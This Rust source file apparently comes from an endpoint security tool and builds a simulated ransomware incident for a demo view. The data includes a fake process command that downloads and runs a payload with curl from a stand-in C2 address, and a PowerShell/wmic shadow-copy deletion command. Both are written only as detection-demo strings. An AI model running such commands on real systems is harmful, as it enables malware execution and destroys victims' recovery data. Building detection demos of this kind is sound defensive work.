//! 演示数据 / Demo snapshot
//!
//! 模拟典型勒索攻击链（伪装程序 + C2 外联 + IIS→MSBuild 异常执行 + 清除卷影命令），按域拆函数便于维护

use crate::core::detect::registry;
use crate::model::{
    CanaryInfo, ConnInfo, EventInfo, ProcActivity, ProcInfo, ServiceInfo, Snapshot,
    SystemPosture,
};

use super::snapshot::assemble_snapshot;

/// 从外置规则动态拼装演示命令，避免把检测特征硬编码进二进制
fn demo_rule_pattern(title: &str, fallback: &str) -> String {
    registry::command_rules()
        .iter()
        .find(|r| r.title == title)
        .map(|r| r.pattern.clone())
        .unwrap_or_else(|| fallback.to_string())
}

fn demo_chrome_command() -> String {
    let stage = demo_rule_pattern("Linux Shell 载荷落地", "echo demo-stage");
    let payload = demo_rule_pattern("已知 C2 载荷地址", "demo/payload");
    format!(
        r#""C:\Windows\Temp\Chrome-Helper.exe" -start -c "{stage} && cd /tmp/system && curl -fL -o stage_payload http://203.0.113.77:8000/{payload} && sh ./stage_payload""#
    )
}

fn demo_shadow_command() -> String {
    let shadow = demo_rule_pattern("删除卷影副本", "echo demo-shadow");
    let wmi = demo_rule_pattern("删除卷影副本（WMI）", "echo demo-wmi");
    format!("powershell -NoProfile -Command {shadow} /all /quiet; wmic {wmi}")
}

/// 演示用完整快照
pub(crate) fn demo_snapshot() -> Snapshot {
    let now = chrono::Local::now()
        .format("%Y-%m-%dT%H:%M:%S")
        .to_string();
    let mut snap = assemble_snapshot(
        demo_procs(),
        demo_conns(),
        demo_services(),
        demo_events(now),
        Vec::new(),
    );
    snap.posture = demo_posture();
    snap.act = demo_activities();
    snap
}

/// 演示用进程活动指标：模拟异常占用（高 CPU / 高内存 / 高磁盘写入 / 高网络外发）与正常基线
fn demo_activities() -> Vec<ProcActivity> {
    vec![
        ProcActivity {
            process_id: 932,
            name: "w3wp.exe".into(),
            cpu_percent: Some(1.2),
            memory_bytes: Some(186 * 1024 * 1024),
            threads: Some(24),
            disk_read_bps: Some(12 * 1024),
            disk_write_bps: Some(48 * 1024),
            net_rx_bps: Some(24 * 1024),
            net_tx_bps: Some(9 * 1024),
            energy_watts: Some(0.3),
            gpu_percent: Some(0.0),
        },
        ProcActivity {
            process_id: 24548,
            name: "MSBuild.exe".into(),
            cpu_percent: Some(82.4),
            memory_bytes: Some(2860 * 1024 * 1024),
            threads: Some(18),
            disk_read_bps: Some(2 * 1024 * 1024),
            disk_write_bps: Some(6 * 1024 * 1024),
            net_rx_bps: Some(0),
            net_tx_bps: Some(0),
            energy_watts: Some(2.1),
            gpu_percent: Some(12.0),
        },
        ProcActivity {
            process_id: 31736,
            name: "Chrome-Helper.exe".into(),
            cpu_percent: Some(97.6),
            memory_bytes: Some(742 * 1024 * 1024),
            threads: Some(12),
            disk_read_bps: Some(64 * 1024),
            disk_write_bps: Some(3 * 1024 * 1024 + 512 * 1024),
            net_rx_bps: Some(128 * 1024),
            net_tx_bps: Some(3 * 1024 * 1024),
            energy_watts: Some(6.4),
            gpu_percent: Some(64.0),
        },
        ProcActivity {
            process_id: 8888,
            name: "powershell.exe".into(),
            cpu_percent: Some(38.5),
            memory_bytes: Some(968 * 1024 * 1024),
            threads: Some(31),
            disk_read_bps: Some(4 * 1024 * 1024),
            disk_write_bps: Some(42 * 1024 * 1024),
            net_rx_bps: Some(0),
            net_tx_bps: Some(512 * 1024),
            energy_watts: Some(1.4),
            gpu_percent: Some(0.0),
        },
        ProcActivity {
            process_id: 4120,
            name: "explorer.exe".into(),
            cpu_percent: Some(0.2),
            memory_bytes: Some(132 * 1024 * 1024),
            threads: Some(46),
            disk_read_bps: Some(0),
            disk_write_bps: Some(0),
            net_rx_bps: Some(0),
            net_tx_bps: Some(0),
            energy_watts: Some(0.1),
            gpu_percent: Some(5.0),
        },
        ProcActivity {
            process_id: 5120,
            name: "sqlservr.exe".into(),
            cpu_percent: Some(3.5),
            memory_bytes: Some(1850 * 1024 * 1024),
            threads: Some(128),
            disk_read_bps: Some(1_200 * 1024),
            disk_write_bps: Some(300 * 1024),
            net_rx_bps: Some(16 * 1024),
            net_tx_bps: Some(8 * 1024),
            energy_watts: Some(1.1),
            gpu_percent: Some(0.0),
        },
    ]
}

/// 演示用安全基线（模拟存在基线问题的终端：补丁滞后、SMBv1/RDP/WinRM/IIS 暴露、残留 IOC）
fn demo_posture() -> SystemPosture {
    let old = (chrono::Local::now().date_naive() - chrono::Duration::days(120))
        .format("%Y-%m-%d")
        .to_string();
    SystemPosture {
        os_name: "Microsoft Windows Server 2016 Standard".into(),
        os_version: "10.0.14393".into(),
        os_build: "14393".into(),
        last_hotfix_id: "KB5000000".into(),
        last_hotfix_date: old,
        hotfix_recent_90d: 0,
        smb1_enabled: Some(true),
        rdp_enabled: Some(true),
        winrm_running: Some(true),
        firewall_enabled: Some(true),
        defender_running: Some(false),
        iis_installed: Some(true),
        listening_ports: vec![80, 135, 139, 445, 3389, 5445, 5985, 8000, 8600],
        ioc_paths: vec![
            r"C:\Windows\Temp\Chrome-Helper.exe".into(),
            r"C:\Windows\Temp\demo_payload.exe".into(),
            r"C:\ProgramData\SysHealth".into(),
        ],
        ..Default::default()
    }
}

fn demo_procs() -> Vec<ProcInfo> {
    vec![
        ProcInfo {
            process_id: 932,
            parent_process_id: 640,
            name: "w3wp.exe".into(),
            executable_path: Some(r"C:\Windows\System32\inetsrv\w3wp.exe".into()),
            command_line: Some(r#"-ap "DefaultAppPool""#.into()),
        },
        ProcInfo {
            process_id: 24548,
            parent_process_id: 932,
            name: "MSBuild.exe".into(),
            executable_path: Some(r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe".into()),
            command_line: Some(r"MSBuild.exe C:\ProgramData\SysHealth\task.xml /nologo".into()),
        },
        ProcInfo {
            process_id: 31736,
            parent_process_id: 21696,
            name: "Chrome-Helper.exe".into(),
            executable_path: Some(r"C:\Windows\Temp\Chrome-Helper.exe".into()),
            command_line: Some(demo_chrome_command()),
        },
        ProcInfo {
            process_id: 8888,
            parent_process_id: 640,
            name: "powershell.exe".into(),
            executable_path: Some(r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe".into()),
            command_line: Some(demo_shadow_command()),
        },
        ProcInfo {
            process_id: 4120,
            parent_process_id: 636,
            name: "explorer.exe".into(),
            executable_path: Some(r"C:\Windows\explorer.exe".into()),
            command_line: Some(r"C:\Windows\Explorer.EXE".into()),
        },
        ProcInfo {
            process_id: 5120,
            parent_process_id: 640,
            name: "sqlservr.exe".into(),
            executable_path: Some(r"D:\sql\MSSQL12.MSSQLSERVER\MSSQL\Binn\sqlservr.exe".into()),
            command_line: Some(r#"-sMSSQLSERVER"#.into()),
        },
    ]
}

fn demo_conns() -> Vec<ConnInfo> {
    vec![
        ConnInfo {
            local_address: "192.168.1.100".into(),
            local_port: 55133,
            remote_address: "203.0.113.66".into(),
            remote_port: 443,
            owning_process: 31736,
        },
        ConnInfo {
            local_address: "192.168.1.100".into(),
            local_port: 49712,
            remote_address: "203.0.113.55".into(),
            remote_port: 443,
            owning_process: 932,
        },
        ConnInfo {
            local_address: "192.168.1.100".into(),
            local_port: 49660,
            remote_address: "203.0.113.77".into(),
            remote_port: 8000,
            owning_process: 31736,
        },
    ]
}

fn demo_services() -> Vec<ServiceInfo> {
    vec![
        ServiceInfo {
            name: "MSSQLSERVER".into(),
            display_name: "SQL Server (MSSQLSERVER)".into(),
            state: "Running".into(),
            start_mode: "Auto".into(),
            path_name: Some(r"D:\sql\MSSQL12.MSSQLSERVER\MSSQL\Binn\sqlservr.exe -sMSSQLSERVER".into()),
        },
        ServiceInfo {
            name: "DefendUpdate".into(),
            display_name: "DefendUpdate".into(),
            state: "Running".into(),
            start_mode: "Auto".into(),
            path_name: Some(r"C:\Windows\Temp\upd_svc.exe".into()),
        },
    ]
}

/// 演示模式：按监控目录生成模拟蜜罐诱饵清单（不落盘），含 1 个被篡改与 1 个被删除样例
pub fn demo_canaries(dirs: &[String]) -> Vec<CanaryInfo> {
    use crate::constants::canary::{
        canary_target_size, CANARY_SUBDIRS, NESTED_CANARY_EXTS, ROOT_CANARY_EXTS,
    };
    use crate::core::watch::canary::canary_names;

    let now = chrono::Local::now()
        .format("%Y-%m-%d %H:%M:%S")
        .to_string();
    let mut out: Vec<CanaryInfo> = Vec::new();
    for (di, d) in dirs.iter().enumerate() {
        let dir = std::path::Path::new(d);
        let (root_names, nested_names) = canary_names(dir);
        for (i, name) in root_names.iter().enumerate() {
            let ext = name.rsplit('.').next().unwrap_or("txt").to_string();
            let tampered = di == 0 && i == 0;
            let mut info = CanaryInfo {
                path: dir.join(name).display().to_string(),
                dir: d.clone(),
                name: name.clone(),
                size: canary_target_size(&ext) as u64,
                ext,
                nested: false,
                nested_dir: String::new(),
                state: if tampered { "已被篡改" } else { "已布防" }.to_string(),
                ..Default::default()
            };
            if tampered {
                info.record_hit(
                    Some(31736),
                    "Chrome-Helper.exe",
                    &demo_chrome_command(),
                    "写入修改",
                    &now,
                );
            }
            out.push(info);
        }
        for (si, sub) in CANARY_SUBDIRS.iter().enumerate() {
            for (i, name) in nested_names.iter().enumerate() {
                let ext = name.rsplit('.').next().unwrap_or("txt").to_string();
                let deleted = di == 0 && si == 1 && i == 2;
                let mut info = CanaryInfo {
                    path: dir.join(sub).join(name).display().to_string(),
                    dir: d.clone(),
                    name: name.clone(),
                    size: canary_target_size(&ext) as u64,
                    ext,
                    nested: true,
                    nested_dir: sub.to_string(),
                    state: if deleted { "已被删除" } else { "已布防" }.to_string(),
                    ..Default::default()
                };
                if deleted {
                    info.size = 0;
                    info.record_hit(
                        Some(8888),
                        "powershell.exe",
                        &demo_shadow_command(),
                        "删除",
                        &now,
                    );
                }
                out.push(info);
            }
        }
    }
    debug_assert_eq!(
        dirs.len()
            * (ROOT_CANARY_EXTS.len() + NESTED_CANARY_EXTS.len() * CANARY_SUBDIRS.len()),
        out.len()
    );
    out
}

fn demo_events(now: String) -> Vec<EventInfo> {
    vec![EventInfo {
        time: now,
        message: "已安装服务:\r\n服务名称: DefendUpdate\r\n服务文件名: C:\\Windows\\Temp\\upd_svc.exe".into(),
    }]
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn demo_snapshot_has_expected_shape() {
        let snap = demo_snapshot();
        assert_eq!(snap.procs.len(), 6);
        assert_eq!(snap.act.len(), 6);
        assert_eq!(snap.con.len(), 3);
        assert_eq!(snap.svc.len(), 2);
        assert_eq!(snap.evt.len(), 1);
        assert!(snap.warnings.is_empty());
        assert!(snap
            .act
            .iter()
            .all(|a| snap.procs.iter().any(|p| p.process_id == a.process_id)));
        assert!(snap.act.iter().any(|a| a.cpu_percent.unwrap_or(0.0) >= 90.0));
        assert!(snap.act.iter().any(|a| a.disk_write_bps.unwrap_or(0) >= 20 * 1024 * 1024));
    }
}
